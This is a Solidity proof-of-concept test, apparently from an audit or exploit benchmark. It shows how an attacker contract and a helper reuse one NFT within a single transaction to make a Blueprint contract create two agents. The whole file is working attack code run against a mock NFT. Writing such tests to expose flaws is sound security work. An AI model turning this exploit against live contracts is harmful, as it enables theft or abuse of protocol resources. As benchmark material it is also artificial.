// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_594_L01_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

interface INFT_594_L01_r1 {
    function transferFrom(address from, address to, uint256 tokenId) external;
}

interface IHelper_594_L01_r1 {
    function create(address blueprint, bytes32 projectId, uint256 tokenId) external;
}

contract MiniNFT_594_L01_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
    }
}

contract Attacker_594_L01_r1 {
    function attack(
        address blueprint,
        address nft,
        uint256 tokenId,
        bytes32 p1,
        bytes32 p2,
        address helper
    ) external {
        IBlueprint_594_L01_r1(blueprint).createAgentWithNFT(p1, "proposal1", address(0), "https://x", tokenId);
        INFT_594_L01_r1(nft).transferFrom(address(this), helper, tokenId);
        IHelper_594_L01_r1(helper).create(blueprint, p2, tokenId);
    }
}

contract Helper_594_L01_r1 {
    function create(address blueprint, bytes32 projectId, uint256 tokenId) external {
        IBlueprint_594_L01_r1(blueprint).createAgentWithNFT(projectId, "proposal2", address(0), "https://x", tokenId);
    }
}

contract Exploit_594_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MiniNFT_594_L01_r1 nft = new MiniNFT_594_L01_r1();
        Attacker_594_L01_r1 attacker = new Attacker_594_L01_r1();
        Helper_594_L01_r1 helper = new Helper_594_L01_r1();

        nft.mint(address(attacker), 1);
        blueprint.setNFTContractAddress(address(nft));

        _attacker(address(attacker));
        _attacker(address(helper));
        _protocol(address(blueprint));

        bytes32 p1 = keccak256("project1");
        bytes32 p2 = keccak256("project2");

        attacker.attack(address(blueprint), address(nft), 1, p1, p2, address(helper));

        assertEq(
            blueprint.getLatestUserProjectID(address(helper)),
            p2,
            "atomic NFT reuse did not create a second agent"
        );
    }
}
